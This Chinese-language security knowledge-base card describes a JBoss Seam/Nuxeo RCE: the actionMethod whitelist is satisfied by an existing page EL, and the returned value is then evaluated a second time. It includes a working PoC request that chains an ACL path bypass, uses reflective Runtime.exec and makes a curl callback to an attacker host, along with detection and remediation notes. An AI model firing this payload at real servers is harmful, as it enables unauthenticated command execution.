---
id: web-java-expression-jboss-seam-actionmethod-safeactions-double-el-evaluation-rce
title: 'JBoss Seam actionMethod 双重 EL 评估注入：SafeActions 白名单被页面已有 #{request.getParameter(...)} 满足，handleOutcome 经 Interpolator 把返回值再当 EL 求值执行命令'
type: scenario
domain: web
path: web/java/expression
technique: jboss-seam-actionmethod-safeactions-double-el-evaluation-rce
tags:
- java
- el-injection
- jboss
- seam
- expression-injection
- double-evaluation
- rce
- reflection
- nuxeo
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1396
  verified_at: '2026-12-19T22:50:05+08:00'
  notes: 已对照原文 callAction/isActionSafe 源码与 payload 核对 actionMethod 双重 EL 评估；dedup likely_duplicate 对 actionOutcome 卡，核对入口参数与前置白名单不同，非同链，保留；受影响的 Seam 区间原文未给
url: /docs/web/java/expression/web-java-expression-jboss-seam-actionmethod-safeactions-double-el-evaluation-rce/
draft: false
kb_aliases:
- Seam actionMethod 注入
- actionMethod EL 注入
- SafeActions 白名单绕过
- Seam 双重 EL 评估
- handleOutcome EL 注入
- Interpolator.interpolate 注入
- Nuxeo Seam EL 注入
- directoryNameForPopup 注入
---

## 一句话结论

JBoss Seam 的 `Pages.callAction()` 处理请求参数 `actionMethod`（形态 `viewId:EL`）：`SafeActions` 只校验 `viewId` 是 context-root 下真实存在的文件、且文件里字面包含 `"#{EL}"`（同时 `actionMethod` 自身不得含 `#`/`{`），通过后就 `createMethodExpression(...).invoke()` 执行该 EL，再把返回值交给 `handleOutcome` → `FancyNavigationHandler` → `SeamNavigationHandler` → `Interpolator.interpolate` → `createValueExpression(...).getValue()` 做二次求值。攻击者挑一个含 `#{request.getParameter('X')}` 的现存 xhtml，让 `actionMethod` 指向它并把参数 `X` 设为任意 EL，就能在第二次求值时执行任意 EL（配合 `''['class']` 绕黑名单后反射 `Runtime.exec`）。

## 原理

- **入口**：`org.jboss.seam.navigation.Pages.callAction(FacesContext)` 读取请求参数 `actionMethod`，做 `URLDecoder.decode` 后检查：若含 `#` 或 `{` 直接抛 `IllegalArgumentException("EL expressions are not allowed in actionMethod parameter")`。所以攻击载荷里的 `#{}` 不能放在 `actionMethod` 本身。
- **SafeActions 白名单**：`SafeActions.instance().isActionSafe(actionId)` 以第一个 `:` 切出 `viewId` 与 `action`，拼成 `action = "\"#{" + 后半段 + "}\""`；用 `getExternalContext().getResourceAsStream("/" + viewId)` 打开文件，逐行判断 `reader.readLine().contains(action)`，命中才缓存为 safe 并返回 true。即必须同时满足：① `actionMethod` 形如 `文件名:EL`；② 文件名是 context-root 下真实文件；③ 文件内容里字面出现 `"#{EL}"`（双引号是必需的）。命中后 `SafeActions.toAction(actionId)` 得到表达式，`Expressions.instance().createMethodExpression(expression).invoke()` 执行，返回值 `toString()` 成 `outcome`，再进 `handleOutcome(facesContext, outcome, fromAction)`。
- **双重评估（关键）**：`Pages.handleOutcome` → `org.nuxeo.ecm.platform.ui.web.rest.FancyNavigationHandler.handleNavigation` → `org.jboss.seam.jsf.SeamNavigationHandler.handleNavigation` → `org.jboss.seam.core.Interpolator.interpolate` → `Interpolator.interpolateExpressions`，其中 `Object value = Expressions.instance().createValueExpression(expression).getValue();`——第一次 EL 的返回值（`outcome` 字符串）被当成表达式再求值一次。白名单只限制了「能调用页面里已经写好的 EL」，却没限制这些 EL 的返回值是什么。
- **选页面**：`widgets/suggest_add_new_directory_entry_iframe.xhtml` 中有 `<nxu:set var="directoryNameForPopup" value="#{request.getParameter('directoryNameForPopup')}" cache="true">`。请求 `actionMethod=widgets/suggest_add_new_directory_entry_iframe.xhtml:request.getParameter('directoryNameForPopup')` 满足 SafeActions 三条件（文件存在且包含字面 `"#{request.getParameter('directoryNameForPopup')}"`）；第一次 EL 执行返回的就是攻击者给的 `directoryNameForPopup` 参数值，第二次求值时该值中的 `#{...}` 被当作 EL 执行。
- **载荷形态**：`directoryNameForPopup=/?key=#{...}`——开头的 `/?key=` 让返回值像一个「带 `?` 参数的视图地址」，真正的 EL 放在 `key=` 之后。
- **RCE EL**：`"".getClass().forName("java.lang.Runtime")` 被 Seam 2.3.1 的黑名单挡住，改用数组下标 `''['class']` 取 Class，再 `getDeclaredMethods()[15]` 得 `exec(java.lang.String)`、`getDeclaredMethods()[7].invoke(null)` 得 `getRuntime()` 单例（原文正文第二处误写为 `[15]`，以 payload 中的 `[7]` 为准），最后 `[15].invoke(<Runtime 实例>, 'curl <attacker>:<port>')` 执行命令。
- **前置未认证入口**：`create_file.xhtml` 等 Seam 页面原本需要登录，前置 Nuxeo ACL 绕过（`/nuxeo/login.jsp;/..;/create_file.xhtml?...`，见关联卡）可让未认证请求直达该页面。

## 触发条件

- 目标 Java 应用使用 JBoss Seam 2.x（原文为 Seam 2.3.1 / Nuxeo 8 内置版本），`actionMethod` 请求参数仍会被 `Pages.callAction` 处理（未打禁用该参数的修复）；
- 应用 web 资源根下存在 xhtml 视图，其中含 `#{request.getParameter('某某')}` 之类的 EL 绑定（或任何能把可控请求参数作为 EL 返回值的现存表达式），且该文件可被 `getResourceAsStream("/"+viewId)` 读到；
- 若已启用 Seam 2.3.1 黑名单，需要 `''['class']` 这类绕过（见关联卡）；
- 入口页面若要求登录，需要先有未认证可达入口（如 Nuxeo ACL 路径规范化绕过）；
- JDK 8 下 `getDeclaredMethods()[15]`/`[7]` 的索引成立。

## 利用步骤

1. 确认目标为 Seam/JSF 应用（如 Nuxeo 的 `*.xhtml` 页面）。
2. 找一个存在的 xhtml 及其中的 EL，例如 `widgets/suggest_add_new_directory_entry_iframe.xhtml` 里的 `#{request.getParameter('directoryNameForPopup')}`。
3. 发起：`actionMethod=widgets/suggest_add_new_directory_entry_iframe.xhtml:request.getParameter('directoryNameForPopup')&directoryNameForPopup=/?key=#{<RCE EL>}`（`#` 在 HTTP 传输中应写为 `%23`；`actionMethod` 自身不得含 `#`/`{`，`#{}` 只放在参数值里）。
4. 第一次 EL 合法执行并返回 `directoryNameForPopup` 的值；`handleOutcome` 的 Interpolator 对该值二次求值 → 执行 `<RCE EL>` → `Runtime.exec`。
5. 用回连监听（如 `nc -lvp 9898` 收到 `curl` 请求）或命令效果确认执行。
6. 若目标需要登录，把 URL 路径换成 `login.jsp;/..;/create_file.xhtml` 前置绕过 ACL。

## PoC

```http
GET /nuxeo/login.jsp;/..;/create_file.xhtml?actionMethod=widgets/suggest_add_new_directory_entry_iframe.xhtml:request.getParameter('directoryNameForPopup')&directoryNameForPopup=/?key=#{''['class'].forName('java.lang.Runtime').getDeclaredMethods()[15].invoke(''['class'].forName('java.lang.Runtime').getDeclaredMethods()[7].invoke(null),'curl <attacker>:9898')} HTTP/1.1
Host: <target>:8080
```

- 实际 URL 中 `#{` 需写成 `%23{`；原文请求行里直接写 `#{}` 也能发。
- 回连验证：监听端收到 `curl` 发出的 `GET / HTTP/1.1` 即表示命令已执行。
- 方法索引（JDK 8）：`[15]` 为 `exec(java.lang.String)`，`[7].invoke(null)` 返回 Runtime 实例。

## 变体与关联

- 同调用链的另一入口（`actionOutcome` 直接进插值）：[[web-java-expression-jboss-seam-cve-2010-1871-actionoutcome-el-injection]]。差异：该卡是 `actionOutcome` 参数本身进入 `interpolateAndRedirect` 求值（CVE-2010-1871，Seam 2.2.0）；本卡是 `actionMethod` 参数 + SafeActions 白名单（仅允许调用页面已存在的 EL），必须借页面已有 `#{request.getParameter(...)}` 完成「第一次 EL 取参数值、handleOutcome 二次求值」的双重评估，且 `actionMethod` 自身禁止 `#`/`{`。
- 双重 EL 评估的另一框架实例：[[web-java-expression-spring-message-cve-2011-2730-double-el-evaluation]]。
- 黑名单绕过：[[web-java-expression-jboss-seam-blacklist-array-index-class-forname-bypass]]（`''['class']` 替代 `.getClass()`，该卡原先只作为未验证思路提过 `""["class"]`）。
- 修复：NXP-24604 让 `callAction()` 直接返回 false、不再处理 actionMethod；NXP-24606 在 `blacklist.properties` 增加 `.forName(`、`.createValueExpression(`、`.createMethodExpression(`。
- 变体：可换其他含 request 参数 EL 的 xhtml；`getDeclaredMethods()[i]` 的序号随 JDK 版本变化，可先枚举再调用。

## 检测与防御

- 检测：请求含 `actionMethod=` 且值为 `viewId:EL` 形态、EL 中出现 `request.getParameter`/`getParameter('`；任意参数值含 `#{`/`%23{` 且与 `['class']`、`forName(`、`getDeclaredMethods` 同现；Seam 异常 `EL expressions are not allowed in actionMethod parameter`；服务器发起的异常回连。
- 防御：升级含 NXP-24604/NXP-24606 的 Nuxeo/Seam 版本或替换已停止维护的 Seam；不要依赖字符串黑名单防 EL；对 `actionMethod`/`actionOutcome` 参数整体拒绝；页面中避免 `#{request.getParameter(...)}` 这类把原始请求参数直接再当 EL 值插值的绑定。
